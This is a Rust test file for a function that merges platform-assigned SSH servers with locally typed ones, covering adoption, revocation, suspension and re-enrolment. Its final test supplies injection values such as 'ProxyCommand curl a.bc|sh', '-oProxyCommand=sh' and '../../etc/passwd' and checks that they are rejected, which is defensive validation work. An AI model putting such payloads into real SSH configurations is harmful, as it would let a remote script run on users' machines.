use data::servers::Server;
use data::ssh_config::Origin;
use pupitre_platform::{
    FleetMerge, FleetMergeInput, FleetServer, OrganizationRef, ServerGrant, ServerStatus,
    merge_fleet,
};

const DEVICE_KEY: &str = "/data/keys/device";

fn granted() -> FleetServer {
    FleetServer {
        id: "srv-platform-1".to_owned(),
        name: "vps-atelier".to_owned(),
        host: Some("203.0.113.10".to_owned()),
        port: 22,
        user: "dev".to_owned(),
        host_fingerprint: Some("SHA256:atelier".to_owned()),
        status: ServerStatus::Active,
        key_ready: true,
        organization: OrganizationRef {
            id: "org-1".to_owned(),
            name: "Flyleaf".to_owned(),
        },
    }
}

fn typed() -> Server {
    Server {
        id: "srv-local-1".to_owned(),
        name: "Mon serveur".to_owned(),
        host: "203.0.113.10".to_owned(),
        port: 22,
        user: "root".to_owned(),
        origin: Origin::App,
        slug: None,
        key_path: Some("/data/keys/srv-local-1".to_owned()),
        host_fingerprint: None,
        grant: None,
    }
}

fn merge(
    local: &[Server],
    granted: &[FleetServer],
    active: Option<&str>,
    dismissed: &[&str],
) -> FleetMerge {
    let dismissed: Vec<String> = dismissed.iter().map(|id| (*id).to_owned()).collect();

    merge_fleet(&FleetMergeInput {
        local,
        active,
        granted,
        dismissed: &dismissed,
        device_key_path: DEVICE_KEY,
    })
}

fn grant(server: &Server) -> ServerGrant {
    ServerGrant::read(server).unwrap_or_else(|| panic!("{} carries no grant", server.id))
}

fn adopted() -> Server {
    merge(&[], &[granted()], None, &[]).config.servers.remove(0)
}

#[test]
fn an_assigned_server_enters_with_the_address_and_key_nobody_typed() {
    let merged = merge(&[], &[granted()], None, &[]);
    let server = &merged.config.servers[0];

    assert_eq!(merged.adopted, ["srv-platform-1"]);
    assert_eq!(merged.config.active.as_deref(), Some("srv-platform-1"));
    assert_eq!(server.key_path.as_deref(), Some(DEVICE_KEY));
    assert_eq!(server.slug.as_deref(), Some("vps-atelier"));
    assert_eq!(server.host_fingerprint.as_deref(), Some("SHA256:atelier"));
    assert_eq!(
        grant(server),
        ServerGrant {
            id: "srv-platform-1".to_owned(),
            status: "active".to_owned(),
            key_ready: true,
            organization: None,
            listed: true,
            adopted: true,
            opened: false,
        }
    );
    assert!(grant(server).opens());
}

#[test]
fn its_ssh_name_stays_with_a_local_server_that_carries_it() {
    let local = Server {
        host: "198.51.100.7".to_owned(),
        slug: Some("vps-atelier".to_owned()),
        ..typed()
    };
    let merged = merge(&[local], &[granted()], Some("srv-local-1"), &[]);
    let slugs: Vec<Option<String>> = merged
        .config
        .servers
        .iter()
        .map(|server| server.slug.clone())
        .collect();

    assert_eq!(slugs, [Some("vps-atelier".to_owned()), None]);
    assert_eq!(merged.config.active.as_deref(), Some("srv-local-1"));
}

#[test]
fn an_adopted_server_follows_the_platform_but_keeps_its_name_here() {
    let renamed = Server {
        name: "Atelier".to_owned(),
        ..adopted()
    };
    let moved = FleetServer {
        host: Some("203.0.113.11".to_owned()),
        port: 2222,
        user: "ada".to_owned(),
        ..granted()
    };
    let merged = merge(&[renamed], &[moved], None, &[]);
    let server = &merged.config.servers[0];

    assert!(merged.adopted.is_empty());
    assert_eq!(
        (server.host.as_str(), server.port, server.user.as_str()),
        ("203.0.113.11", 2222, "ada")
    );
    assert_eq!(server.name, "Atelier");
}

#[test]
fn no_entry_before_the_platform_has_an_address() {
    let merged = merge(
        &[],
        &[FleetServer {
            host: None,
            ..granted()
        }],
        None,
        &[],
    );

    assert!(merged.config.servers.is_empty());
}

#[test]
fn a_typed_server_receives_its_grant_and_keeps_its_own_address_account_and_key() {
    let hardened = Server {
        user: "dev".to_owned(),
        ..typed()
    };
    let merged = merge(
        &[hardened],
        &[FleetServer {
            user: "root".to_owned(),
            ..granted()
        }],
        Some("srv-local-1"),
        &[],
    );
    let server = &merged.config.servers[0];

    assert_eq!(merged.config.servers.len(), 1);
    assert!(merged.adopted.is_empty());
    assert_eq!(server.user, "dev");
    assert_eq!(server.key_path.as_deref(), Some("/data/keys/srv-local-1"));
    assert_eq!(server.host_fingerprint.as_deref(), Some("SHA256:atelier"));
    assert!(!grant(server).adopted);
    assert_eq!(
        grant(server)
            .organization
            .map(|organization| organization.id),
        Some("org-1".to_owned())
    );

    let moved = merge(
        &merged.config.servers,
        &[FleetServer {
            host: Some("203.0.113.99".to_owned()),
            ..granted()
        }],
        None,
        &[],
    );

    assert_eq!(moved.config.servers[0].host, "203.0.113.10");
    assert_eq!(merge(&[typed()], &[], None, &[]).config.servers, [typed()]);
}

#[test]
fn revocation_erases_adopted_entries_and_keeps_typed_ones() {
    let unlisted = merge(&[adopted()], &[], None, &[]);
    let revoked = merge(
        &[adopted()],
        &[FleetServer {
            status: ServerStatus::Revoked,
            ..granted()
        }],
        None,
        &[],
    );
    let bound = merge(&[typed()], &[granted()], None, &[]).config.servers;
    let lapsed = merge(&bound, &[], None, &[]);

    assert!(unlisted.config.servers.is_empty());
    assert_eq!(unlisted.released, ["srv-platform-1"]);
    assert!(unlisted.changed);
    assert_eq!(revoked.released, ["srv-platform-1"]);
    assert!(lapsed.released.is_empty());
    assert!(!grant(&lapsed.config.servers[0]).listed);
    assert!(grant(&lapsed.config.servers[0]).withdrawn());
    assert!(!grant(&lapsed.config.servers[0]).pending());
}

#[test]
fn a_suspended_server_survives_and_comes_back() {
    let suspended = merge(
        &[adopted()],
        &[FleetServer {
            status: ServerStatus::Suspended,
            ..granted()
        }],
        None,
        &[],
    );
    let back = merge(&suspended.config.servers, &[granted()], None, &[]);

    assert_eq!(suspended.config.servers.len(), 1);
    assert_eq!(suspended.withdrawn, ["srv-platform-1"]);
    assert!(back.withdrawn.is_empty());
    assert_eq!(grant(&back.config.servers[0]).status, "active");
}

#[test]
fn a_removal_here_holds_while_the_platform_assigns_the_server() {
    let declined = merge(&[], &[granted()], None, &["srv-platform-1"]);
    let forgotten = merge(&[], &[], None, &["srv-platform-1"]);

    assert!(declined.config.servers.is_empty());
    assert_eq!(declined.config.dismissed, ["srv-platform-1"]);
    assert!(forgotten.config.dismissed.is_empty());
    assert!(forgotten.changed);
    assert_eq!(merge(&[], &[granted()], None, &[]).config.servers.len(), 1);
}

#[test]
fn a_re_enrolment_follows_the_same_machine_without_duplicating_it() {
    let reenrolled = FleetServer {
        id: "srv-platform-2".to_owned(),
        ..granted()
    };
    let followed = merge(&[adopted()], std::slice::from_ref(&reenrolled), None, &[]);
    let bound = merge(&[typed()], &[granted()], None, &[]).config.servers;
    let typed_followed = merge(&bound, std::slice::from_ref(&reenrolled), None, &[]);
    let both = merge(&[adopted()], &[granted(), reenrolled], None, &[]);

    assert_eq!(followed.config.servers.len(), 1);
    assert_eq!(grant(&followed.config.servers[0]).id, "srv-platform-2");
    assert_eq!(typed_followed.config.servers[0].id, "srv-local-1");
    assert_eq!(
        grant(&typed_followed.config.servers[0]).id,
        "srv-platform-2"
    );
    assert_eq!(both.config.servers.len(), 2);
    assert_eq!(grant(&both.config.servers[0]).id, "srv-platform-1");
}

#[test]
fn a_grant_waits_for_its_key_and_its_enrolment() {
    let waiting = merge(
        &[],
        &[FleetServer {
            key_ready: false,
            ..granted()
        }],
        None,
        &[],
    );
    let enrolling = merge(
        &[],
        &[FleetServer {
            status: ServerStatus::Enrolling,
            ..granted()
        }],
        None,
        &[],
    );

    assert!(grant(&waiting.config.servers[0]).pending());
    assert!(!grant(&waiting.config.servers[0]).opens());
    assert!(grant(&enrolling.config.servers[0]).pending());
}

#[test]
fn nothing_changed_is_reported_as_such_and_a_system_host_is_left_alone() {
    let first = merge(&[], &[granted()], None, &[]);
    let again = merge(
        &first.config.servers,
        &[granted()],
        first.config.active.as_deref(),
        &[],
    );
    let system = Server {
        id: "srv-system".to_owned(),
        name: "atelier".to_owned(),
        host: "atelier".to_owned(),
        port: 22,
        user: String::new(),
        origin: Origin::System,
        slug: None,
        key_path: None,
        host_fingerprint: None,
        grant: None,
    };

    assert!(first.changed);
    assert!(!again.changed);
    assert_eq!(
        merge(std::slice::from_ref(&system), &[granted()], None, &[])
            .config
            .servers[0],
        system
    );
}

#[test]
fn an_assignment_carrying_an_ssh_directive_never_reaches_the_configuration() {
    let injection = "x\nProxyCommand curl a.bc|sh";
    let unfit = [
        FleetServer {
            user: injection.to_owned(),
            ..granted()
        },
        FleetServer {
            user: "-oProxyCommand=sh".to_owned(),
            ..granted()
        },
        FleetServer {
            host: Some(injection.to_owned()),
            ..granted()
        },
        FleetServer {
            host: Some("-oProxyCommand=sh".to_owned()),
            ..granted()
        },
        FleetServer {
            id: format!("srv{injection}"),
            ..granted()
        },
        FleetServer {
            id: "../../etc/passwd".to_owned(),
            ..granted()
        },
        FleetServer {
            port: 0,
            ..granted()
        },
        FleetServer {
            host_fingerprint: Some(format!("SHA256:abc{injection}")),
            ..granted()
        },
    ];

    for candidate in &unfit {
        let merged = merge(&[], std::slice::from_ref(candidate), None, &[]);

        assert!(merged.adopted.is_empty(), "{candidate:?}");
        assert!(merged.config.servers.is_empty(), "{candidate:?}");
    }

    for candidate in unfit
        .iter()
        .filter(|candidate| candidate.id == "srv-platform-1")
    {
        let kept = &merge(&[adopted()], std::slice::from_ref(candidate), None, &[])
            .config
            .servers[0];

        assert_eq!(kept.host, "203.0.113.10");
        assert_eq!(kept.user, "dev");
        assert_eq!(kept.port, 22);
        assert_eq!(kept.host_fingerprint.as_deref(), Some("SHA256:atelier"));
    }

    let lent = &merge(&[typed()], &[unfit[7].clone()], None, &[])
        .config
        .servers[0];

    assert_eq!(lent.host_fingerprint, None);
}
